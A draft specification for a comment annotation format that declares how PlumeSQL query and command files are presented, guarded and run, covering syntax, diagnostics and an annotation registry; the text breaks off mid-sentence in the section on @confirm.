# The Comment Annotation Format

**Specification, version 1.0 (draft)**

Status: working draft, maintained alongside its reference implementation
(PlumeSQL). The reference implementation keeps a machine-readable
registry of the annotations and the placeholders, and a test suite holds
it and this document in agreement, so a change to either without the
other fails its build.

---

## 1. Introduction

This document specifies a **comment annotation format**: the way a
plain SQL or command file declares, inside its own comments, how it is
to be presented, guarded and executed. Two things are specified, and
they are separable. The SYNTAX (sections 5 through 7) is a general
carrier for such declarations, tied to no particular purpose. The
VOCABULARY (sections 8 through 11) is the **action** vocabulary: it
packages a file into one executable question together with everything
a program needs to present, refresh, guard and act on its answer: a
description, a refresh policy, buttons on the result's rows, a
confirmation, an icon, a color. Other vocabularies over the same syntax exist
and are expected (14.1).

A file carrying the action vocabulary is an **action file**, and it
comes in two kinds (in PlumeSQL's own words such a file is an EXTENSION, a
query extension `name.plumesql.sql` or a command extension `name.plumesql.run`;
this specification keeps "action" for what the file
declares, the format being independent of any one host):

- a **query action**: SQL statements, asked of a PostgreSQL database,
  answered by a result set;
- a **command action**: one operating system command, executed directly
  (never through a shell), answered by the program's own output.

Everything the file declares about itself is written in
**annotations**. An annotation is a construct of its own: a line whose
first printable text is `@` followed by a keyword (`@description`,
`@refresh`), applying to the code directly below it. The comment is its
**carrier**: an annotation rides inside an ordinary comment of the
file's base format so that it cannot disturb the execution of the code
it describes, and the carrier's form follows that base format (SQL
comments in a query action, `#` lines in a command action). To anything
that is not an implementation of this specification, an action file is
therefore an ordinary SQL file or an ordinary text file: valid input
for every other tool that reads its base format.

The format is designed around three commitments:

1. **No escaping.** An annotation's value is the rest of its line,
   verbatim. Nothing is quoted, so nothing must be escaped, and the whole
   class of quoting mistakes cannot be made. The one structured value
   shape a few annotations accept (the two-parameter form, 6.4) is
   recognized by the value's WHOLE shape and never by escape
   characters, so the commitment holds there too.
2. **No injection, by construction.** Values that come from data (a
   clicked row, a connection's parameters) travel as bound parameters or
   as single argv elements. There is no code path in a conforming
   implementation where data is concatenated into SQL text or into a
   shell command line. The one further road, `@inline` (8.27), exists
   for the statements that cannot bind at all, and it is not
   concatenation either: the value is quoted by the database server's
   own quoting functions before it enters the text.
3. **Nothing in silence.** Anything an implementation cannot read is
   diagnosed with its location. An annotation with a typo that quietly
   does nothing is the worst outcome this format permits.

## 2. Conformance language

The key words MUST, MUST NOT, REQUIRED, SHALL, SHALL NOT, SHOULD, SHOULD
NOT, RECOMMENDED, MAY and OPTIONAL in this document are to be interpreted
as described in RFC 2119 and RFC 8174 when, and only when, they appear in
all capitals.

An implementation conforms to this specification when it satisfies every
MUST-level requirement in sections 4 through 11. Section 12 (execution
environment) binds only implementations that execute actions, not those
that merely parse or edit them.

## 3. Terminology

- **Action**: the file as a whole, of either kind.
- **The action's own command**: the first command in the file; the one
  that runs when the action runs.
- **Button command**: in a query action, any command after the first,
  declared with `@button` or `@open`, run against one row of the result.
- **Header**: the run of comments that opens a command's text; the place
  annotations are read from.
- **Annotation**: a declaration of the form `@name value` that opens its
  line and applies to the code below it, carried inside a comment
  (section 6).
- **Scope**: which header an annotation belongs in: the action's own
  (`action` scope) or a button command's (`button` scope).
- **Kind**: which kind of file may carry an annotation: `query`,
  `command`, or both.
- **Row reference** (`$column`): inside a button command or a button's
  `@confirm` text, the clicked row's value of that column.
- **Placeholder** (`{name}`): a value the executing application holds
  before the action runs (connection parameters, the clock).
- **Diagnostic**: a reported problem, carrying the line it is on and the
  text it is about.

## 4. Encoding and file identification

- An action file is UTF-8 text. A leading byte order mark MUST be
  stripped before anything else reads the text, including before SQL is
  sent to a server.
- The file name extension identifies the kind: `.sql` is a query action,
  `.run` is a command action, compared case-insensitively. An unknown
  extension MUST be read as a query action.
- Line endings MAY be LF or CRLF; the grammar below treats `\r` as
  trailing whitespace.

## 5. Document structure

### 5.1 Query actions

A query action is a sequence of SQL statements. Statement boundaries are
top-level `;` characters: a `;` inside a string literal, a comment or a
dollar-quoted body is not a boundary, so an implementation MUST segment
statements with a lexer that understands those forms (single- and
double-quoted strings with doubled-quote escapes, `--` line comments,
nestable `/* */` block comments, `$tag$ ... $tag$` bodies).

- The **first** command is the action's own: everything up to and
  including the first top-level `;`, run whole. It MAY hold more than
  one statement where no top-level `;` separates them.
- **Every command after the first is a button command** and MUST carry
  `@button` or `@open` in its header. A later command without either
  MUST be diagnosed ("says less than it means") and MUST NOT run.

### 5.2 Command actions

A command action is a header of `#` comment lines followed by exactly
ONE command:

```
# @description Back up this database, custom format
# @env PGPASSWORD={password}
# @alert-on-success Wrote {db}-{timestamp}.dump
pg_dump --host={host} --port={port} --username={user} --no-password \
        --format=custom --dbname={db} --file={db}-{timestamp}.dump
```

- The comment marker is `#`. (This kind is not SQL.)
- A command line ending in a trailing `\` continues on the next line;
  the continuation lines are joined into one command.
- A second command in the file MUST be diagnosed, and the file MUST NOT
  half-run.

### 5.3 Headers

A command's header is **the comment run that opens its text**: starting
at the command's first non-whitespace character, consecutive comments
(with only whitespace between them) up to the first non-comment
character. A comment anywhere else (inside a command, after the last
one, in the middle of a statement) is ordinary prose and MUST NOT be
applied. This is what makes a `-- @description` quoted in the middle
of a query harmless. An implementation MAY diagnose annotation lines
found in a comment run AFTER the last command as a header with no
command under it (the reference implementation does, for both kinds:
a `@button` with nothing to run, a `@color` below the command that can
never apply), and
MUST still apply none of them.

Annotations therefore always stand ABOVE the code they configure: a
header's annotations apply to the command directly below them, and to
nothing else in the file.

## 6. Annotation syntax

Conceptually an annotation is the `@name value` text alone; the comment
around it is its **carrier** (section 1). In this version of the format the carrier is
REQUIRED: a line that opens with `@name` outside a comment is not an
annotation, it is the base format's own text. The carrier's form
follows the base format: `--` lines and `/* */` blocks in a query
action, `#` lines in a command action.

### 6.1 Grammar

Within a header, each comment LINE is examined independently. A line
declares an annotation if and only if, after the comment introducer and
leading trivia, its first printable text is `@` followed by a name:

```
annotation-line = introducer *trivia "@" name [ WSP value ]
introducer      = 1*"-" 1*"-" / 1*"#" / "/*" / ""   ; a run of the marker's
                                                ; characters is one introducer
                                                ; (---- or ##); "" on a block
                                                ; comment's continuation lines
trivia          = WSP / "*"                     ; any amount of whitespace, and
                                                ; a block comment's decorative
                                                ; stars
name            = ALPHA *( ALPHA / DIGIT / "_" / "-" )
value           = rest of the line, trimmed     ; may be empty
```

A line whose name is followed AT ONCE by a colon (`@owner: sales`) is
not an annotation: it is a tag line (6.6).

### 6.2 The line-opens rule

The `@name` MUST be the first printable text of its comment line, after
whitespace and (in block comments) decorative `*` characters. Anything
else in front of it (a bullet, a dash, a word) makes the whole line
prose: `- @description` in a comment *documents* the annotation instead
of *being* one. Both comment forms carry annotations: `--` lines and
`/* */` blocks alike, each LINE of a block read independently, including
the block's opening line (`/* @description ...` reads).

### 6.3 Case

Annotation names and their keyword values are case-insensitive:
`@DESC`, `@Refresh 5S` and `at END` all read. Column names in values
follow the SQL identifier convention of the reference implementation:
compared case-insensitively unless written double-quoted.

### 6.4 Values

An annotation's value is **the rest of its line, trimmed**. Nothing is
quoted and nothing is escaped: an apostrophe, a double quote and a `$`
are just text. A value therefore cannot span lines.

**The two-parameter form.** The annotations whose subsections say so
(`@confirm` and the `@alert-on-*` family, which put text in a dialog,
and the three declarations `@file`, `@dir` and `@var`, whose pair is a
prompt and a default, 8.7) additionally accept their whole value as two
quoted parameters, a TITLE and a text:

```
@confirm "Cancel it?", "Cancel the running query on backend $pid?"
```

The reading is decided by the value's WHOLE shape and by nothing else.
A value reads as two parameters if and only if it is, in order: an
opening `"`, a title holding no `"`, a closing `"`, a `,` (surrounding
whitespace allowed), an opening `"`, the text, and a closing `"` as the
value's LAST character. The title is what stands between its quotes;
the text is everything between its opening quote and that final one,
and MAY therefore itself contain `"`. There are no escape characters.
Any value that does not match the whole shape is ONE parameter,
verbatim, exactly as every other value reads, so no pre-existing file
changes meaning; an empty title (`""`) reads as no title, and the
dialog keeps its default name (the action's or the button's own).

### 6.5 Aliases

An annotation MAY have aliases (section 8's table); an alias reads
exactly as its canonical name. Documentation and completion SHOULD teach
the canonical name only.

### 6.6 Tag lines

A comment line whose name is followed at once by a colon is a TAG line,
never an annotation:

```
tag-line = introducer *trivia "@" name ":" [ value ]
```

```sql
-- Orders of the day.
-- @owner: sales
-- @pii:
SELECT * FROM orders;
```

A tag describes the code under the comment for the tools around the
file (a search, a diagram, an outline); this specification gives it no
meaning of its own and no processor acts on it. A processor MUST NOT
read a tag line as an annotation and MUST NOT diagnose it, wherever it
stands. The colon is what tells the two apart: `@owner sales` is an
annotation named `owner` (unknown, and diagnosed per section 7),
`@owner: sales` is a tag. No annotation's name is ever followed by a
colon, so no annotation reads differently under this rule.

## 7. Processing model and diagnostics

- **Unknown names.** An `@name` in a header that this specification does
  not define MUST be diagnosed, naming the known annotations. It MUST NOT
  be silently ignored: silent typos are the failure mode this format is
  designed against. Where the name is one slip from a known one (a
  letter missing, one too many or one wrong, two neighbours swapped, or
  `_` written for `-`), the diagnostic SHOULD name that one first.
  (Outside a header the same text is prose; see 5.3.) A tag line (6.6)
  is not an annotation and is never diagnosed.
- **Wrong scope.** A known annotation in the other scope's header MUST
  be diagnosed, saying which header it wants (see section 9.1). It MUST
  NOT be silently applied to the header it sits in.
- **Wrong kind.** A known annotation in a file of the kind it does not
  belong to MUST be diagnosed, saying which kind carries it.
- **The friendly reading.** A diagnosed line degrades as locally as
  possible: an unreadable `@at` leaves the button at its default place
  rather than removing the button; a `@button` with no label is no button
  at all, because a button without words cannot be shown. Each
  annotation's subsection in section 8 states its own failure behavior.
- **One mistake, one diagnostic.** Repeating runs (a refresh timer) MUST
  NOT repeat an unchanged diagnostic; a diagnostic is repeated when what
  is wrong changes.
- **Repeats.** Where a subsection says "once per header", a repeat MUST
  be diagnosed and the FIRST occurrence kept. Action-scope annotations
  not so marked follow last-wins: the final readable occurrence applies.

## 8. The annotations

The registry, in one table. **Scope** and **Kind** are defined in
section 3; **Default when absent** is normative: an absent annotation
MUST behave exactly as described.

| Annotation | Alias | Syntax | Scope | Kind | Default when absent |
|---|---|---|---|---|---|
| `@description` | `@desc` | `@description <text>` | action | query, command | no description: the tab and the tree row show the file name alone |
| `@refresh` | | `@refresh <interval>` | action | query | no timer: the action runs when opened and on Run again |
| `@hide` | | `@hide <column> [, <column> ...]` | action | query | every column the query selects is shown |
| `@noedit` | | `@noedit` | action | query | the implementation's own editing of a result's rows is offered wherever it can be |
| `@toolbar` | | `@toolbar [place] [icon] [label]` | action | query, command | no button of its own |
| `@color` | | `@color <name>` | action | query, command | no color: every mark of the action wears the ordinary chrome |
| `@face` | | `@face result\|run\|source` | action | query, command | `source`: a click on the file's row opens the file, as for any file |
| `@remember` | | `@remember [<parameter> [, <parameter> ...]]` | action | query | a file opened again asks for its parameters from what the file itself says |
| `@connection` | | `@connection <id, name or url>` | action | query, command | the action runs on the connection the gesture came with, and the user may pick another |
| `@extension` | | `@extension <id>[:<tab>] [\| <id>[:<tab>] ...] [as <title>] [open\|only\|beside] [, ...]` | action | query | this file's results carry only what an implementation's result-shaping extensions scope to them on their own; where the line sits MAY narrow it to one query |
| `@inputs` | | `@inputs [<id>:] <key>=<value> [, <key>=<value> ...]` | action | query | a result view's inputs take the view's own defaults, and the implementation MAY ask for one that has none |
| `@ask` | | `@ask [<key> [, <key> ...]]` | action | query | the implementation asks for inputs only when a required one has no answer |
| `@noask` | | `@noask` | action | query | the implementation asks for inputs when a required one has no answer |
| `@format` | | `@format <column> [, <column> ...] = <formula>` | action | query | the result's columns show as the server sent them, or as an implementation's result-shaping extensions shape them |
| `@computed` | | `@computed <column> [at start\|at end\|after <column>\|before <column>] = <formula>` | action | query | the result has the columns the query selects and no others of the file's making |
| `@for` | | `@for <object type> [, <object type> ...]` | action | query, command | the action belongs to no object: it is opened from the actions list alone, and the object placeholders (11.1) are undefined |
| `@env` | | `@env <key>=<value>` | action | command | the command inherits the application's own environment and nothing more |
| `@args` | | `@args` | action | command | the command takes no arguments from whoever runs it: running it with some MUST be refused |
| `@file` | | `@file <name> ["<prompt>", "<default>"]` | action, button | query, command | nothing is asked for: the command runs on what it already knows |
| `@dir` | | `@dir <name> ["<prompt>", "<default>"]` | action, button | query, command | no directory is asked for either |
| `@var` | | `@var <name>=<value> or @var <name> ["<prompt>", "<default>"]` | action, button | query, command | no names open beyond the registry's and the inputs' |
| `@open-on-success` | | `@open-on-success <path>` | action | command | nothing is opened when the command succeeds |
| `@open-on-failure` | | `@open-on-failure <path>` | action | command | nothing is opened when the command fails |
| `@open-on-done` | | `@open-on-done <path>` | action | command | nothing is opened on completion |
| `@alert-on-success` | | `@alert-on-success <text> or "<title>", "<text>"` | action | command | no dialog on success: the terminal is the answer |
| `@alert-on-failure` | | `@alert-on-failure <text> or "<title>", "<text>"` | action | command | no dialog on failure: the exit code and the output already say it |
| `@alert-on-done` | | `@alert-on-done <text> or "<title>", "<text>"` | action | command | no dialog on completion |
| `@format-keywords` | | `@format-keywords lower\|upper\|preserve` | action | query | the implementation's own formatter configuration applies unchanged |
| `@format-commas` | | `@format-commas trailing\|leading` | action | query | as above |
| `@format-indent` | | `@format-indent <spaces>` | action | query | as above |
| `@format-width` | | `@format-width <columns>` | action | query | as above |
| `@readonly` | | `@readonly` | action | query | the run guard follows the implementation's own configuration |
| `@confirm-writes` | | `@confirm-writes` | action | query | as above |
| `@parse` | | `@parse off\|markers\|outline\|both` | action | query | the implementation's own live validation configuration applies unchanged |
| `@allow` | | `@allow <check> [, <check> ...]` | action | query | every check the implementation offers marks what it finds |
| `@include` | | `@include <path> [<key>=<value> [, <key>=<value> ...]]` | action | query | the file runs the statements written in it and no others |
| `@link` | | `@link <path> [<parameter>=<value> [, <parameter>=<value> ...]] [as <title>]` | action | query | the result opens no other file |
| `@button` | `@row-action`, `@action` | `@button <label>` | button | query | the command is not a button, which is why a second command without it is reported |
| `@open` | | `@open <label>` | button | query | the command ACTS (`@button`) rather than navigating |
| `@on` | | `@on <column>` | button | query | the button gets a column of its own, placed by `@at` |
| `@confirm` | | `@confirm <text> or "<title>", "<text>"` | action, button | query, command | no question: the action and its buttons run on the click |
| `@at` | | `@at start\|end\|before <column>\|after <column>\|top` | button | query | `start` |
| `@inline` | | `@inline <name> literal\|identifier\|list` | action, button | query | every value travels bound; a utility statement then refuses to run |
| `@pick` | | `@pick <name> <query> or @pick <name> <table> [(<column>)]` | action, button | query, command | the field is typed: no list of values is offered |
| `@choices` | | `@choices <name> <value> [= <description>] [, ...]` | action, button | query, command | the field is typed: any value is accepted and the server judges it |
| `@help` | | `@help <name> <text>` | action, button | query, command | the field carries its prompt alone |

### 8.1 `@description <text>`

One line about what the action shows. Presentation is the
implementation's (a tab subtitle, a tree row, a tooltip). An empty value
MUST be diagnosed.

### 8.2 `@refresh <interval>`

Re-run the action's own command on a timer. The value is a duration in
PostgreSQL's interval vocabulary: `3s`, `30 seconds`, `5min`, `1h`; a
bare number is seconds. A value that does not parse, or is under one
second (a refresh under a second is a loop on the database, not a
refresh), MUST be diagnosed and MUST leave the action timerless.

An implementation MUST NOT let the timer run while nobody can see the
result (an inactive tab, a hidden window): a refresh nobody reads is
pure load on the database. Timer interactions with `@confirm`
and with run logging are specified in 9.4.

### 8.3 `@hide <column> [, <column> ...]`

Keep the named result columns out of the presented grid while leaving
their values available to row references (`$column`, section 10) and to
`@on`. Names are comma-separated, and several `@hide` lines in one
header ADD UP (like `@for`, `@extension` and `@inputs`; other repeated
lines are last-wins, section 7). Implementations SHOULD diagnose a
hidden column no button reads (9.5).

### 8.4 `@toolbar [place] [icon] [label]`

Ask the application for a button of its own (in the reference
implementation: its extensions toolbar, a row of the window's own; the
editor's toolbar; a result's header), one click from anywhere,
which DOES the action: a query action runs, a command action runs. The
value is written in the order the button is drawn: an icon, a label, or
an icon then a label. The icon is one of three forms: an `<svg ... </svg>`
run (the line's own drawing), `<logo/>` (the action's published logo,
when the presenting application knows one for it; in the reference
implementation the marketplace manifest's icon) or `<kind/>` (the
application's icon for the action's kind, query or command). Whatever
lies outside the icon is the label. **Every button has an icon**: a
line that wrote none gets the kind's icon, exactly as `<kind/>`, and a
`<logo/>` with no logo to draw falls to the kind's icon too, silently.
The label is optional: a line with none shows the icon alone and
carries the file name without its extension as the button's name (its
tooltip), so a bare `@toolbar` is a complete answer, an icon button
named after the file.

An optional PLACE word MAY stand first, one of `start`, `end`, `left`,
`left-top`, `left-below`, `left-bottom`, `right`, `right-top`,
`right-below`, `right-bottom`, `statusbar`, `editor`, `results` (and
`toolbar` for `start`, `status` for `statusbar`, `result` for `results`),
case-insensitive like every keyword. It names where the button stands:
`start` is the implementation's primary button row at its start (the
default), `end` the same row at its end, `left` and `right` a vertical
strip on that side at its top, above the strip's own tabs (`left-top` and
`right-top` say the same), `left-below` and `right-below` that strip
under its tabs, `left-bottom` and `right-bottom` that strip's foot,
`statusbar` the implementation's status line, `editor` the toolbar of the
editor the user is working in (the button then runs on that editor's
connection) and `results` the header of the result on screen. At
`results` an action that also carries `@for` (8.28) is offered for the
relations the result's statement reads whose type it names, the object
placeholders filled from the relation the user picks (one relation
needs no pick); an implementation that cannot tell the statement's
relations offers the button plain. An implementation without a place
MUST fall back to the nearest one it has (a strip's below or bottom to
its top, a strip to the row, a status line or an editor toolbar to the
row) rather than drop the button. A first word that is a place word is
the place and never part of the label; a label that must
begin with such a word is written after an icon. In a strip the button
is the icon alone and the label its tooltip, whatever the line wrote.

**The icon MUST be rebuilt, never passed through.** An action file
travels between people, and markup rendered as received would carry
scripts, event handlers, foreign content and styles. A conforming
implementation MUST reassemble the icon from a recognized-element
whitelist (`svg`, `g`, `path`, `circle`, `ellipse`, `rect`, `line`,
`polyline`, `polygon`) with drawing attributes only, dropping anything
else whole, contents and all. An icon that draws nothing after that MUST
be diagnosed, and the button falls back to the kind's icon. The
implementation sizes the icon; `currentColor` follows the surrounding
chrome's color. The `<logo/>` and `<kind/>` forms carry no markup of the
file's own and need no rebuild.

### 8.5 `@color <name>`

Give the action a color, worn by every mark that stands for the action
in the presenting application (in the reference implementation: the
row's mark in its pane, the toolbar button, the tab). The value is
one of ten names, case-insensitive like every keyword value:

`blue`, `cyan`, `teal`, `green`, `olive`, `amber`, `orange`, `red`,
`pink`, `lavender`

The vocabulary is names and never raw color values, deliberately: an
action file is opened under themes its author never saw, and a raw
value could break a theme's contrast. What a name renders as
is the implementation's business: it SHOULD paint each name with a hue
of its own palette that a reader would call by that name, and it MUST
render the same name identically on every surface that wears it. An
empty value, and a name outside the vocabulary, MUST be diagnosed, and
the action keeps its ordinary presentation.

A color is presentation only. It MUST NOT change execution and MUST NOT
stand in for a confirmation: the annotation that guards a destructive
run is `@confirm` (8.21).

### 8.6 `@env <key>=<value>`

Set one environment variable for the command this file runs; one `@env`
line per variable. The value is everything after the first `=`, and MAY
hold placeholders. This is the ONLY place the `{password}` placeholder
may appear (section 11.3). A line without a `=` MUST be diagnosed.

### 8.7 `@file <name> ["<prompt>", "<default>"]`

Declare a FILE INPUT: a value the running user picks when the command
runs, before anything else happens. The first word of the value is the
input's name and MUST follow the placeholder name grammar (a letter,
then letters, digits or `_`, compared case-insensitively); the rest of
the line is the prompt the user is asked with, the name standing in
when there is none.

A declared name opens `{name}` as a placeholder valid in THIS HEADER's
command alone: in the command, in `@env` values, in the completion
hooks and in `@confirm`. It expands exactly as a registry placeholder
does (one argv element, a bound parameter in a query, plain text in
messages, 11.2), with its value filled in on the side that asked the
user. The three declaring annotations (`@file`, `@dir`, `@var`) belong
to both kinds and both scopes: above a query action's own command they
ask before it runs; above a BUTTON's command they ask on the click,
with the clicked row in hand (10); a command action has only its own
scope.

**One form.** Every asked input of ONE command is asked in ONE dialog,
in written order, in the shape of the implementation's row form: a
label per input (its prompt), a control fitted to the parameter's type
as the server describes it (the reference implementation asks the
server to describe the statement before the dialog opens; a type it
cannot learn is text), a Browse button beside a file or directory
field, one gesture to run and one to leave. Dismissing the dialog MUST
run nothing, exactly as a declined `@confirm` (8.21) runs nothing; a
field sends what it holds, an empty one the empty string, and NULL is
an explicit gesture of its own beside the field (a toggle), never
inferred from an empty box. NULL belongs to a QUERY's values, which
bind as parameters: a command's values are argument text, which has no
NULL, so a command's form MUST NOT offer the toggle. When every asked
input is a `@file` or `@dir` with no default, an
implementation MAY open the pickers directly, in written order, in
place of the dialog (the same question in fewer gestures); a dismissed
picker then runs nothing, as the dialog would have. In the same spirit,
when a COMMAND asks exactly ONE input and it is a `@var` with no list
(no `@pick`, no `@choices`), an implementation MAY ask it in a
single-line input box in place of the dialog, its prompt beside the
box and its default filled in; dismissing the box runs nothing, and a
required value holds the box open while it is empty.

**Required, or not, by the default.** The value MAY take the
two-parameter shape of 6.4, `"<prompt>", "<default>"`, on all three
declaring annotations: the default fills the field when the form opens
(a path for `@file` and `@dir`, a value for `@var`; expanded as a
message, 11.2) and the user may change it. A declaration that writes
NO default declares a value that MUST be given: the form MUST NOT run
while such a field is empty, and SHOULD say beside the field that it
holds the run. A written default, the empty one `""` included, makes
the empty answer valid. There is no marker for "required": a name
without a default is asked and has to be answered, a name with one may
be accepted as written. Requirements:

- The name MUST NOT be one the registry already defines (11.1): an
  `@file db` MUST be diagnosed, or the file's reading would depend on
  which build's registry is larger.
- The same name declared twice MUST be diagnosed and the repeat
  ignored; several `@file` lines with distinct names ask in written
  order.
- The implementation asks with a FILE picker over the files the action
  can reach (in the reference implementation: the workspace). A
  dismissed picker MUST run nothing, as above.
- The input's value is data, never code: it travels by the same rules
  as every other value (sections 11.2 and 12.1), and it can never
  become the secret (11.3 names the only channel).

### 8.8 `@dir <name> ["<prompt>", "<default>"]`

Declare a DIRECTORY INPUT: exactly as 8.7, except the picker offers
directories (the workspace root among them), so a command that writes a
tree can ask where it goes. Every rule of 8.7 applies unchanged, and
the declaring annotations (`@file`, `@dir` and `@var`, 8.9) share ONE
name space: a name may be declared once, by any of them.

The picker SHOULD also let the user name a directory that does not
exist yet. One that is named MUST NOT be created in silence: the
implementation asks first, creates it only on the user's own yes, and
a declined creation runs nothing, exactly as a dismissed picker.

### 8.9 `@var <name>=<value>` or `@var <name> ["<prompt>", "<default>"]`

Open one more placeholder name for this file, like `@file` and `@dir`
do, with the value coming from the file itself or from a typed answer.
The name follows 8.7's grammar and rules unchanged (never a registry
name, declared once, one name space with the other two), with one
addition: the name MAY be written the way a query writes a parameter
(11.2), PostgreSQL's positional `$1`, `$name`, psql's `:name` or
`{name}`. A positional one has no other name (`@var $1 "How many",
"10"`); any other declares the same input as its bare name, so `@var
$since` and `@var since` are one declaration of `since`, which every
spelling binds. The same holds for every line that names an input it
describes (`@file`, `@dir`, 8.26, 8.33, 8.34). The character directly
after the name decides the form: `=` DECLARES the value, whitespace or
the end of the line ASKS for one. The reading is decided by the value's
shape alone (6.4).

**In a file that is not an action.** An implementation that reads these
lines in a plain SQL script, to describe the parameters its statements
carry, MUST take a bare name and a spelled one as the same declaration
there too: `@var since`, `@var $since` and `@var :since` each describe
the parameter the statements write as `$since`, `:since` or `{since}`
(the statement the line stands above, or every statement for the file's
header). A name none of them writes SHOULD be diagnosed.
`@file` and `@dir` MUST NOT be read in such a file: its statements go
to the server, to which a path picked where the file is edited means
nothing. A line there that carries one is prose.

**The declared form** (`@var <name>=<value>`) names a value the file
builds itself: the value is the rest of the line after the first `=`,
trimmed, and MAY hold registry placeholders and this file's asked
inputs. It exists for the value a file says more than once (the path in
the command, in `@confirm` and in an alert): written once, the dialogs
cannot drift from the command. A use of `{name}` reads exactly as if
the value's text stood in its place, expanded by the rules of wherever
it stands (11.2). Requirements:

- An empty value MUST be diagnosed: a name that expands to nothing is
  a mistake this format does not keep quiet about.
- The value MUST NOT reference another `@var` name, its own included:
  substitution is one step deep, so there is no declaration order to
  learn and no cycle to detect.
- `{password}` MUST be refused in the value, by parsers and again by an
  executing implementation: a name that hid the secret would carry it
  wherever the name goes, and the secret has one channel (11.3).
- A declared name that nothing in the file reads SHOULD be diagnosed,
  like a hidden column no button uses (9.5): it declares more than the
  file means.

**The asked form** (`@var <name> [<prompt>]`) is the third input:
exactly as 8.7, except the user TYPES the value instead of picking a
path (a schema name, a job count, a label). Every rule of 8.7 applies
unchanged: asked in the one form with the other inputs, a dismissed
form runs nothing, and the value is data, never code (11.2, 12.1). The
typed value is VISIBLE: it travels where the file's other values travel
(an argument list, a message), and an implementation SHOULD say so
where it asks; it can never become the secret, whose only channel is
11.3: the value is substituted as given and MUST NOT be read again for
placeholders (11.2), so a typed `{password}` stays those characters.

**A default.** The asked form's value MAY take the two-parameter shape
of 6.4, `"<prompt>", "<default>"`: the default fills the field when the
form opens and the user may change it. The default is a MESSAGE value
(11.2): registry placeholders expand in it as text, and in button scope
`$column` references fill in from the clicked row before the form
opens, so a button that changes a value opens with the row's value in
the field:

```
-- @var rate "New rental rate", "$rental_rate"
```

A one-parameter value is the prompt alone, the field opens empty and
the value is required (8.7).

### 8.10 `@open-on-success <path>`

When the command finishes with exit code 0, open the named file in the
application. The path MAY hold placeholders, and is resolved against the
workspace unless absolute. A file that is not there when this hook fires
SHOULD be reported: the command succeeded and still did not write what
its own file promised. Placeholder expansion for this value MUST happen
where the secret lives (the server side of a split implementation),
never in a client that must not hold secrets; the same holds for every
hook in both families.

### 8.11 `@open-on-failure <path>`

When the command finishes with a nonzero exit code, open the named file
in the application: the log or partial output a tool writes when it
fails, next to the output that shows why. The path reads exactly as in
8.10, and the two MAY stand together, each naming its own file.

### 8.12 `@open-on-done <path>`

When the command finishes, whatever the exit code, open the named file
IF IT EXISTS at that moment. A file that does not exist is silence by
design, not a diagnostic: after a failure the file may legitimately
never have been written. This is the outcome-blind member of its
family and MUST NOT be combined with 8.10 or 8.11 (see 9.6).

### 8.13 `@alert-on-success <text>`

When the command finishes with exit code 0, show the text in an alert
the user acknowledges (one affirmative button, nothing to decide).
Placeholders are filled in, so the text can name the file it wrote.
The alert does not replace the chronological record of the run (9.6).

All three alert annotations accept the two-parameter value form (6.4):
`"<title>", "<text>"` names the dialog's title as well, placeholders
filled into both parts; a one-parameter value is the message alone, and
the dialog is titled with the action's own name.

### 8.14 `@alert-on-failure <text>`

When the command finishes with a nonzero exit code, show the text in
the same kind of alert. The text is the FILE's own message ("The
restore failed, read restore.log"), not the error: the verbatim output
and the exit code stay where the implementation reports failures, and
this alert supplements them. MAY stand together with 8.13, each outcome
with its own text.

### 8.15 `@alert-on-done <text>`

When the command finishes, whatever the exit code, show the text in the
same kind of alert: for a message that does not depend on the outcome.
This is the outcome-blind member of its family and MUST NOT be combined
with 8.13 or 8.14 (see 9.6).

### 8.16 The `@format-*` family

This file's own formatter options, one annotation per option so that
each line is one declaration, like everything else in the format:

- `@format-keywords lower|upper|preserve`: what a formatter does to
  SQL keywords.
- `@format-commas trailing|leading`: where the comma goes when a list
  breaks over lines.
- `@format-indent <spaces>`: spaces per nesting level, a positive
  integer.
- `@format-width <columns>`: the line width the formatter aims for,
  an integer of at least 20.

An option the file does not set MUST fall back to the implementation's
own formatter configuration; the family overrides only what it names,
so a file keeps its own style wherever it is opened. A value outside the
vocabulary MUST NOT apply and SHOULD be diagnosed. Implementations
without a formatter MUST accept and ignore the family.

### 8.17 `@readonly` and `@confirm-writes`

The file's own word on what its runs may do. Both take no value:

- `@readonly`: runs from this file MUST NOT change structure or data.
  Where the executing session offers a server-enforced read-only mode
  (PostgreSQL's `default_transaction_read_only`), implementations MUST
  enforce it there, so the refusal is the server's own statement error
  and covers what static classification cannot see (a function body
  that writes). Where the mode permits it, an already-open transaction
  MUST be hardened too (PostgreSQL allows read-write to read-only at
  any point; the reverse only before the first query, so REMOVING the
  annotation frees an open transaction only when it ends).
  Implementations without such a mode MUST refuse the run client side
  instead.
- `@confirm-writes`: every run from this file that changes structure
  or data MUST ask first, one confirmation per run, by the
  implementation's own classification.

A file may only TIGHTEN what its connection allows, never loosen it: a
read-only connection stays read only whatever the file says, a
stricter guard configuration wins over `@confirm-writes`, so no file
can switch anyone's safety off. Both
present, `@readonly` wins. Implementations that execute nothing MUST
accept and ignore both.

### 8.18 `@button <label>`

Declare the command below as a BUTTON on every row of the action's
result, under this label. The command runs with the clicked row's values
bound for its `$column` references, and the implementation reports what
the server said. With `@on`, the label names the ACT rather than
labelling a visible button: the confirmation's title, the record's
words, the cell's tooltip. An empty label MUST be diagnosed and the
command MUST NOT become a button.

### 8.19 `@open <label>`

Declare the command below as a NAVIGATION on every row: clicking it runs
the command with that row's values, and its answer replaces the grid,
one step deeper in the same view, with a way back. The label names what
it opens: the button's text, the step's name in the trail. Everything
else reads as `@button`: `@on`, `@at` and `@confirm` mean here what
they mean there. An empty label MUST be diagnosed.

A navigation and an act MUST be told apart visibly (the reference
implementation draws a chevron on navigations): one click ends a
stranger's transaction and the other only looks, so the two MUST NOT
look alike.

**In a file that is not an action.** An implementation MAY read `@button`,
`@open`, `@on`, `@at`, `@hide`, `@noedit`, `@confirm` and `@inline` in a plain SQL
script. There a command whose header carries `@button` or `@open` is a
button of the nearest command above it whose header carries neither, and
that command's result is the one whose rows and columns the button reads.
Running the script MUST NOT execute the buttons with it; an
implementation MAY execute one the user chose alone. A button SHOULD
execute in the session the script ran in. `@hide`, `@noedit` and `@confirm` belong to
the command below them, or to every command when they stand in the file's
header, set apart from the first command by a blank line. The alias
`@action` MUST NOT be read there, and a mistake in these lines MUST NOT
stop the script.

### 8.20 `@on <column>`

Put this button ON an existing result column instead of a column of its
own: that column's cells become the button and keep their values, so the
value is read and clicked in one place. The value MUST be exactly one
column name. Dependencies and conflicts: section 9.3.

Cell semantics: only the value is the click target; a NULL cell is not
a button (there is no value to act on); the cell remains selectable and
copyable like any other.

### 8.21 `@confirm <text>`

Ask the text as a question before running, wherever the annotation
stands:

- **Button scope**: before the button's command runs. `$column`
